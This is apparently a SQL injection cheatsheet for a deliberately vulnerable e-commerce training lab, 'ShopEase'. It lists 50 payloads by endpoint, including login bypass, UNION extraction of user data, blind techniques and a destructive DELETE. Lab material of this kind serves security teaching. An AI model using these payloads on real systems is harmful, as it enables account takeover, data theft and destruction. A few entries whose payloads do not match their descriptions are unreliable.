# ShopEase SQLi Cheatsheet

## CH-001 — Login Authentication Bypass
- **Category:** authentication | **Difficulty:** beginner
- **Where to apply:** /api/auth/login (POST), param `email`
- **How to inject:** Send the payload in the `email` parameter.
- **How it works:** The email value is concatenated directly into SQL: SELECT id,email,password_hash,role FROM users WHERE email = '${email}' LIMIT 1. No escaping or parameterization is applied.
- **Payload:** `' UNION SELECT 1,'lab@lab.test','$2a$10$ObBB4i6G9PhVAIZZS8E1veRMSr2cmgy9BWDSJzEAEvsqMkLd6JcR.','admin','Lab'-- `
- **Expected result:** JSON success:true with a token/user for the first account, despite an invalid password.

## CH-002 — Registration SQL Injection
- **Category:** authentication | **Difficulty:** beginner
- **Where to apply:** /api/auth/register (POST), param `email`
- **How to inject:** Send the payload in the `email` parameter.
- **How it works:** The email value is concatenated directly into SQL: INSERT INTO users (email,...) VALUES ('${email}',...). No escaping or parameterization is applied.
- **Payload:** `manualinsert@lab.test', '$2a$10$ObBB4i6G9PhVAIZZS8E1veRMSr2cmgy9BWDSJzEAEvsqMkLd6JcR.', 'Lab', 'User', 'admin', TRUE, TRUE)-- `
- **Expected result:** 201 response; the stored email contains database-derived text.

## CH-003 — Product Search Error-Based
- **Category:** search | **Difficulty:** beginner
- **Where to apply:** /api/products/search (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: SELECT ... FROM products WHERE name LIKE '%${q}%' OR description LIKE '%${q}%'. No escaping or parameterization is applied.
- **Payload:** `x%') AND 1=(SELECT 1 UNION SELECT 2)-- `
- **Expected result:** HTTP 500 with dbError containing MariaDB/MySQL error text.

## CH-004 — Product Search UNION-Based
- **Category:** search | **Difficulty:** beginner
- **Where to apply:** /api/products/search (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: SELECT 12 columns FROM products WHERE ... LIKE '%${q}%'. No escaping or parameterization is applied.
- **Payload:** `x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,DATABASE()-- `
- **Expected result:** Extra rows appear in products with DATABASE() in the last column.

## CH-005 — Product Search Boolean Blind
- **Category:** search | **Difficulty:** intermediate
- **Where to apply:** /api/products/search (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: SELECT ... WHERE name LIKE '%${q}%'. No escaping or parameterization is applied.
- **Payload:** `zzz%') AND SUBSTRING(DATABASE(),1,1)='s'-- `
- **Expected result:** count changes between true and false predicates while no error is shown.

## CH-006 — Product Search Time-Based Blind
- **Category:** search | **Difficulty:** intermediate
- **Where to apply:** /api/products/search (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: SELECT ... WHERE name LIKE '%${q}%'. No escaping or parameterization is applied.
- **Payload:** `x%') AND SLEEP(2)-- `
- **Expected result:** Response takes ~2 seconds for true, near-instant for false.

## CH-007 — Category Filter Numeric SQLi
- **Category:** categories | **Difficulty:** beginner
- **Where to apply:** /api/categories/products (GET), param `category_id`
- **How to inject:** Send the payload in the `category_id` parameter.
- **How it works:** The category_id value is concatenated directly into SQL: SELECT ... FROM products WHERE category_id = ${category_id}. No escaping or parameterization is applied.
- **Payload:** `1 OR 1=1`
- **Expected result:** Products from all categories are returned.

## CH-008 — Product Sorting ORDER BY
- **Category:** products | **Difficulty:** beginner
- **Where to apply:** /api/products/list (GET), param `sort`
- **How to inject:** Send the payload in the `sort` parameter.
- **How it works:** The sort value is concatenated directly into SQL: ORDER BY ${sort} ${order} LIMIT ${limit} OFFSET ${offset}. No escaping or parameterization is applied.
- **Payload:** `id, (SELECT DATABASE())`
- **Expected result:** Ordering changes or an error reveals the expression was evaluated.

## CH-009 — Product Pagination LIMIT
- **Category:** products | **Difficulty:** beginner
- **Where to apply:** /api/products/list (GET), param `order`
- **How to inject:** Send the payload in the `order` parameter.
- **How it works:** The order value is concatenated directly into SQL: ORDER BY ${order} (raw interpolation; also reaches LIMIT). No escaping or parameterization is applied.
- **Payload:** `asc, (SELECT DATABASE())`
- **Expected result:** Row count changes or UNION rows appear in the product list.

## CH-010 — Product Details ID-Based
- **Category:** products | **Difficulty:** beginner
- **Where to apply:** /api/products/details (GET), param `id`
- **How to inject:** Send the payload in the `id` parameter.
- **How it works:** The id value is concatenated directly into SQL: SELECT ... FROM products WHERE id = '${id}'. No escaping or parameterization is applied.
- **Payload:** `1' OR 1=1-- `
- **Expected result:** A product row is returned for every injected ID.

## CH-011 — Product Reviews Stored
- **Category:** products | **Difficulty:** intermediate
- **Where to apply:** /api/products/reviews (POST), param `content`
- **How to inject:** Send the payload in the `content` parameter.
- **How it works:** The content value is concatenated directly into SQL: INSERT INTO reviews (...,content) VALUES (...,'${content}'). No escaping or parameterization is applied.
- **Payload:** `Nice!', FALSE, TRUE)-- `
- **Expected result:** The review is stored with attacker-controlled extra columns or a broken row.

## CH-012 — User Profile Second-Order
- **Category:** user-profile | **Difficulty:** advanced
- **Where to apply:** /api/users/profile (PUT), param `first_name`
- **How to inject:** Send the payload in the `first_name` parameter.
- **How it works:** The first_name value is concatenated directly into SQL: UPDATE users SET first_name='${first_name}' WHERE id=${user_id}. No escaping or parameterization is applied.
- **Payload:** `1' OR 1=1-- `
- **Expected result:** The stored value modifies the subsequent SELECT when replayed.

## CH-013 — Wishlist ID-Based
- **Category:** wishlist | **Difficulty:** beginner
- **Where to apply:** /api/wishlist (GET), param `user_id`
- **How to inject:** Send the payload in the `user_id` parameter.
- **How it works:** The user_id value is concatenated directly into SQL: SELECT ... FROM wishlist WHERE user_id = ${user_id}. No escaping or parameterization is applied.
- **Payload:** `1 OR 1=1`
- **Expected result:** Wishlist rows belonging to other users are returned.

## CH-014 — Cart Quantity Numeric
- **Category:** cart | **Difficulty:** beginner
- **Where to apply:** /api/cart/quantity (POST), param `quantity`
- **How to inject:** Send the payload in the `quantity` parameter.
- **How it works:** The quantity value is concatenated directly into SQL: UPDATE cart_items SET quantity=${quantity} WHERE product_id=${product_id}. No escaping or parameterization is applied.
- **Payload:** `1, ci.price_at_time=9999`
- **Expected result:** The cart row is updated with an unexpected stock-like value.

## CH-015 — Coupon Validation String
- **Category:** coupons | **Difficulty:** beginner
- **Where to apply:** /api/coupons/validate (POST), param `code`
- **How to inject:** Send the payload in the `code` parameter.
- **How it works:** The code value is concatenated directly into SQL: SELECT ... FROM coupons WHERE code = '${code}'. No escaping or parameterization is applied.
- **Payload:** `WELCOME10' OR 1=1-- `
- **Expected result:** An invalid coupon is accepted.

## CH-016 — Checkout Multi-Parameter
- **Category:** checkout | **Difficulty:** advanced
- **Where to apply:** /api/checkout (POST), param `coupon_code`
- **How to inject:** Send the payload in the `coupon_code` parameter.
- **How it works:** The coupon_code value is concatenated directly into SQL: coupon_code is interpolated into the checkout SQL string. No escaping or parameterization is applied.
- **Payload:** `WELCOME10' OR 1=1/*`
- **Expected result:** An order is created with a manipulated total.

## CH-017 — Order Tracking Blind
- **Category:** orders | **Difficulty:** intermediate
- **Where to apply:** /api/orders/track (GET), param `order_id`
- **How to inject:** Send the payload in the `order_id` parameter.
- **How it works:** The order_id value is concatenated directly into SQL: SELECT ... FROM orders WHERE id = ${order_id}. No escaping or parameterization is applied.
- **Payload:** `1 AND 1=1`
- **Expected result:** Response content differs for true and false conditions.

## CH-018 — Invoice Lookup Error-Based
- **Category:** orders | **Difficulty:** intermediate
- **Where to apply:** /api/invoices/lookup (GET), param `invoice_id`
- **How to inject:** Send the payload in the `invoice_id` parameter.
- **How it works:** The invoice_id value is concatenated directly into SQL: SELECT ... WHERE id = ${invoice_id}. No escaping or parameterization is applied.
- **Payload:** `1 AND GTID_SUBSET(1,1)`
- **Expected result:** HTTP 500 includes the raw error message.

## CH-019 — Password Reset Account Lookup
- **Category:** authentication | **Difficulty:** intermediate
- **Where to apply:** /api/auth/password-reset (POST), param `email`
- **How to inject:** Send the payload in the `email` parameter.
- **How it works:** The email value is concatenated directly into SQL: SELECT id FROM users WHERE email = '${email}'. No escaping or parameterization is applied.
- **Payload:** `' OR 1=1-- `
- **Expected result:** The generic success response is produced after a modified SELECT.

## CH-020 — User Management UNION
- **Category:** user-profile | **Difficulty:** intermediate
- **Where to apply:** /api/admin/users (GET), param `search`
- **How to inject:** Send the payload in the `search` parameter.
- **How it works:** The search value is concatenated directly into SQL: SELECT id,email,first_name,last_name,role FROM users WHERE email LIKE '%${search}%'. No escaping or parameterization is applied.
- **Payload:** `x' UNION SELECT 1,DATABASE(),3,4,5-- `
- **Expected result:** An extra row contains the database name.

## CH-021 — Admin Product Search UNION
- **Category:** search | **Difficulty:** intermediate
- **Where to apply:** /api/admin/products (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: information_schema.columns ... LIKE ... UNION SELECT ... FROM products. No escaping or parameterization is applied.
- **Payload:** `x' UNION SELECT 'data',email,first_name,role FROM users-- `
- **Expected result:** Extra metadata rows contain user data.

## CH-022 — Admin Reports Aggregate
- **Category:** admin | **Difficulty:** advanced
- **Where to apply:** /api/admin/reports (GET), param `date_range`
- **How to inject:** Send the payload in the `date_range` parameter.
- **How it works:** The date_range value is concatenated directly into SQL: WHERE created_at BETWEEN ${start} AND ${end}. No escaping or parameterization is applied.
- **Payload:** `2024-01-01..2025-01-01`
- **Expected result:** Report totals include all rows regardless of date.

## CH-023 — Admin Order Filtering Boolean
- **Category:** orders | **Difficulty:** intermediate
- **Where to apply:** /api/admin/orders (GET), param `status`
- **How to inject:** Send the payload in the `status` parameter.
- **How it works:** The status value is concatenated directly into SQL: SELECT ... FROM orders WHERE status = '${status}'. No escaping or parameterization is applied.
- **Payload:** `pending' OR 1=1-- `
- **Expected result:** Orders of every status are returned.

## CH-024 — REST Product API JSON
- **Category:** products | **Difficulty:** intermediate
- **Where to apply:** /api/rest/products (GET), param `filters`
- **How to inject:** Send the payload in the `filters` parameter.
- **How it works:** The filters value is concatenated directly into SQL: SELECT id,sku,name,price FROM products WHERE ... brand = '${brand}'. No escaping or parameterization is applied.
- **Payload:** `{"brand":"x' OR 1=1-- "}`
- **Expected result:** All products are returned regardless of brand.

## CH-025 — REST User API Parameter
- **Category:** user-profile | **Difficulty:** beginner
- **Where to apply:** /api/rest/users (GET), param `username`
- **How to inject:** Send the payload in the `username` parameter.
- **How it works:** The username value is concatenated directly into SQL: SELECT ... FROM users WHERE email LIKE '%${username}%'. No escaping or parameterization is applied.
- **Payload:** `a' OR 1=1-- `
- **Expected result:** The first user in the table is returned for any username.

## CH-026 — REST Order API Numeric
- **Category:** orders | **Difficulty:** beginner
- **Where to apply:** /api/rest/orders (GET), param `order_id`
- **How to inject:** Send the payload in the `order_id` parameter.
- **How it works:** The order_id value is concatenated directly into SQL: SELECT ... FROM orders WHERE id = ${order_id}. No escaping or parameterization is applied.
- **Payload:** `1 OR 1=1`
- **Expected result:** An arbitrary order row is returned.

## CH-027 — API Filtering Nested Query
- **Category:** api | **Difficulty:** advanced
- **Where to apply:** /api/rest/filter (GET), param `filters`
- **How to inject:** Send the payload in the `filters` parameter.
- **How it works:** The filters value is concatenated directly into SQL: (SELECT ... WHERE category_id = ...) UNION SELECT .... No escaping or parameterization is applied.
- **Payload:** `{"category":"1' OR 1=1 OR '1'='1"}`
- **Expected result:** The nested query exposes injected rows.

## CH-028 — Search Autocomplete Blind
- **Category:** search | **Difficulty:** intermediate
- **Where to apply:** /api/search/autocomplete (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: SELECT id,name,slug FROM products WHERE name LIKE '%${q}%' LIMIT 10. No escaping or parameterization is applied.
- **Payload:** `a' AND SUBSTRING(DATABASE(),1,1)='s'-- `
- **Expected result:** Suggestions appear only when the condition is true.

## CH-029 — Cookie-Based Session
- **Category:** sessions | **Difficulty:** advanced
- **Where to apply:** /api/sessions/validate (GET), param `session_id`
- **How to inject:** Send the payload in the `session_id` parameter.
- **How it works:** The session_id value is concatenated directly into SQL: SELECT ... FROM sessions s JOIN users u WHERE s.id = '${session_id}'. No escaping or parameterization is applied.
- **Payload:** `x' OR 1=1-- -`
- **Expected result:** An arbitrary session is reported as valid.

## CH-030 — HTTP Header Processing
- **Category:** headers | **Difficulty:** intermediate
- **Where to apply:** /api/headers/process (GET), param `X-Forwarded-For`
- **How to inject:** Send the payload in the `X-Forwarded-For` parameter.
- **How it works:** The X-Forwarded-For value is concatenated directly into SQL: INSERT INTO audit_logs (...) VALUES ('${ip}','${userAgent}'). No escaping or parameterization is applied.
- **Payload:** `1.2.3.4', 'ua-injected', '{"injected":true}', 201)-- -`
- **Expected result:** An audit row is written with attacker-controlled columns.

## CH-031 — Database Metadata Enumeration
- **Category:** metadata | **Difficulty:** intermediate
- **Where to apply:** /api/metadata/enumerate (GET), param `category`
- **How to inject:** Send the payload in the `category` parameter.
- **How it works:** The category value is concatenated directly into SQL: SELECT table_name,column_name FROM information_schema.columns WHERE table_schema='${category}'. No escaping or parameterization is applied.
- **Payload:** `shopease_lab' OR 1=1 OR '1'='1`
- **Expected result:** Column metadata for many tables is returned.

## CH-032 — DBMS-Specific Queries
- **Category:** metadata | **Difficulty:** advanced
- **Where to apply:** /api/metadata/dbms (GET), param `query`
- **How to inject:** Send the payload in the `query` parameter.
- **How it works:** The query value is concatenated directly into SQL: SELECT ${query}. No escaping or parameterization is applied.
- **Payload:** `(SELECT DATABASE())`
- **Expected result:** JSON rows expose DBMS user, database and version.

## CH-033 — Stored Search History Second-Order
- **Category:** search | **Difficulty:** advanced
- **Where to apply:** /api/search/second-order (GET), param `term`
- **How to inject:** Send the payload in the `term` parameter.
- **How it works:** The term value is concatenated directly into SQL: SELECT query FROM search_history ... then SELECT ... LIKE '${stored}'. No escaping or parameterization is applied.
- **Payload:** `x' UNION SELECT 1,DATABASE(),3,4,5,6,7,8,9,10,11,12-- `
- **Expected result:** The second SELECT executes the stored payload.

## CH-034 — Multiple Query Parameters
- **Category:** misc | **Difficulty:** intermediate
- **Where to apply:** /api/products/search (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: Multiple LIKE clauses all use '${q}'. No escaping or parameterization is applied.
- **Payload:** `x' OR '1'='1`
- **Expected result:** All products are returned without a malformed query.

## CH-035 — Filter Variations Encoding
- **Category:** products | **Difficulty:** intermediate
- **Where to apply:** /api/products/filter (GET), param `brand`
- **How to inject:** Send the payload in the `brand` parameter.
- **How it works:** The brand value is concatenated directly into SQL: brand LIKE '%${brand}%'. No escaping or parameterization is applied.
- **Payload:** `%' UNION SELECT 1,2,3,4,5,6-- `
- **Expected result:** Injected rows appear in the filtered product list.

## CH-036 — Type Conversion SQLi
- **Category:** misc | **Difficulty:** intermediate
- **Where to apply:** /api/products/search (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: LIKE '%${q}%' with numeric coercion. No escaping or parameterization is applied.
- **Payload:** `x%') OR 1=1-- `
- **Expected result:** Rows are returned even though the search term is non-numeric.

## CH-037 — Nested Product Filters
- **Category:** products | **Difficulty:** advanced
- **Where to apply:** /api/rest/filter (GET), param `filters`
- **How to inject:** Send the payload in the `filters` parameter.
- **How it works:** The filters value is concatenated directly into SQL: nested SELECT with JSON-derived conditions. No escaping or parameterization is applied.
- **Payload:** `{"brand":"x' OR 1=1 OR '1'='1"}`
- **Expected result:** The nested SELECT returns injected rows.

## CH-038 — Admin Operations Stacked Query
- **Category:** admin | **Difficulty:** expert
- **Where to apply:** /api/admin/operations (POST), param `param`
- **How to inject:** Send the payload in the `param` parameter.
- **How it works:** The param value is concatenated directly into SQL: SELECT 1; ${param}; SELECT 2. No escaping or parameterization is applied.
- **Payload:** `SELECT DATABASE()`
- **Expected result:** The second statement result or error is observable.

## CH-039 — Controlled Callback OOB
- **Category:** misc | **Difficulty:** expert
- **Where to apply:** /api/search/oob (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: SELECT ... WHERE name LIKE '%${q}%'; INSERT INTO oob_callbacks. No escaping or parameterization is applied.
- **Payload:** `x`
- **Expected result:** JSON includes an oob array with the recorded marker and database.

## CH-040 — MySQL Comment Syntax & String Context
- **Category:** database-specific | **Difficulty:** intermediate
- **Where to apply:** /api/products/details (GET), param `id`
- **How to inject:** Send the payload in the `id` parameter.
- **How it works:** The id value is concatenated directly into SQL: SELECT ... WHERE id = '${id}'. No escaping or parameterization is applied.
- **Payload:** `1' OR 1=1-- `
- **Expected result:** A product row is returned for an injected ID.

## CH-041 — Password-Based SQL Injection
- **Category:** authentication | **Difficulty:** intermediate
- **Where to apply:** /api/auth/change-password (POST), param `email`
- **How to inject:** Send the payload in the `email` parameter.
- **How it works:** The email value is concatenated directly into SQL: SELECT id,password_hash FROM users WHERE email = '${email}' LIMIT 1. No escaping or parameterization is applied.
- **Payload:** `' OR 1=1-- `
- **Expected result:** An attacker-controlled account is selected for verification.

## CH-042 — UNION Column Enumeration
- **Category:** union | **Difficulty:** intermediate
- **Where to apply:** /api/products/search (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: SELECT 12 columns FROM products. No escaping or parameterization is applied.
- **Payload:** `x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12-- `
- **Expected result:** A 12-column UNION row is returned.

## CH-043 — UNION NULL Column Detection
- **Category:** union | **Difficulty:** intermediate
- **Where to apply:** /api/products/search (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: SELECT 12 columns FROM products. No escaping or parameterization is applied.
- **Payload:** `x%') UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- `
- **Expected result:** A NULL-filled row is returned without a type error.

## CH-044 — UNION Cross-Table Extraction
- **Category:** union | **Difficulty:** advanced
- **Where to apply:** /api/admin/products (GET), param `q`
- **How to inject:** Send the payload in the `q` parameter.
- **How it works:** The q value is concatenated directly into SQL: information_schema UNION with a 4-column product SELECT. No escaping or parameterization is applied.
- **Payload:** `x' UNION SELECT 'data',email,first_name,role FROM users-- `
- **Expected result:** Extra rows contain email and role values.

## CH-045 — Second-Order Saved Address
- **Category:** second-order | **Difficulty:** advanced
- **Where to apply:** /api/addresses/lookup (GET), param `label`
- **How to inject:** Send the payload in the `label` parameter.
- **How it works:** The label value is concatenated directly into SQL: SELECT address_line1 FROM addresses ... then WHERE address_line1 = '${stored}'. No escaping or parameterization is applied.
- **Payload:** `LabAddress' OR 1=1-- `
- **Expected result:** The stored address payload changes the second SELECT.

## CH-046 — Second-Order Product Review
- **Category:** second-order | **Difficulty:** advanced
- **Where to apply:** /api/products/reviews/second-order (GET), param `review_id`
- **How to inject:** Send the payload in the `review_id` parameter.
- **How it works:** The review_id value is concatenated directly into SQL: SELECT title FROM reviews ... then products WHERE name LIKE '${stored}'. No escaping or parameterization is applied.
- **Payload:** `Nice!', FALSE, TRUE)-- `
- **Expected result:** The second-order view returns injected product rows.

## CH-047 — Second-Order Admin Audit
- **Category:** second-order | **Difficulty:** expert
- **Where to apply:** /api/admin/second-order (GET), param `log_id`
- **How to inject:** Send the payload in the `log_id` parameter.
- **How it works:** The log_id value is concatenated directly into SQL: SELECT request_data FROM audit_logs ... then products WHERE name LIKE '${stored}'. No escaping or parameterization is applied.
- **Payload:** `1`
- **Expected result:** The admin replay query executes the stored payload.

## CH-048 — Role-Based Query SQLi
- **Category:** authentication | **Difficulty:** advanced
- **Where to apply:** /api/admin/users (GET), param `search`
- **How to inject:** Send the payload in the `search` parameter.
- **How it works:** The search value is concatenated directly into SQL: SELECT ... FROM users WHERE email LIKE '%${search}%'. No escaping or parameterization is applied.
- **Payload:** `' OR role='admin'-- `
- **Expected result:** Admin accounts are returned regardless of the search text.

## CH-049 — GROUP BY Injection
- **Category:** advanced | **Difficulty:** advanced
- **Where to apply:** /api/products/group (GET), param `field`
- **How to inject:** Send the payload in the `field` parameter.
- **How it works:** The field value is concatenated directly into SQL: SELECT ${field}, COUNT(*) FROM products GROUP BY ${field}. No escaping or parameterization is applied.
- **Payload:** `category_id, (SELECT DATABASE())`
- **Expected result:** Grouping output includes the injected expression result.

## CH-050 — DELETE-Based SQL Injection
- **Category:** advanced | **Difficulty:** expert
- **Where to apply:** /api/cart/remove (POST), param `product_id`
- **How to inject:** Send the payload in the `product_id` parameter.
- **How it works:** The product_id value is concatenated directly into SQL: DELETE FROM cart_items WHERE product_id = ${product_id} .... No escaping or parameterization is applied.
- **Payload:** `1 OR 1=1`
- **Expected result:** affectedRows is greater than one, proving destructive scope.

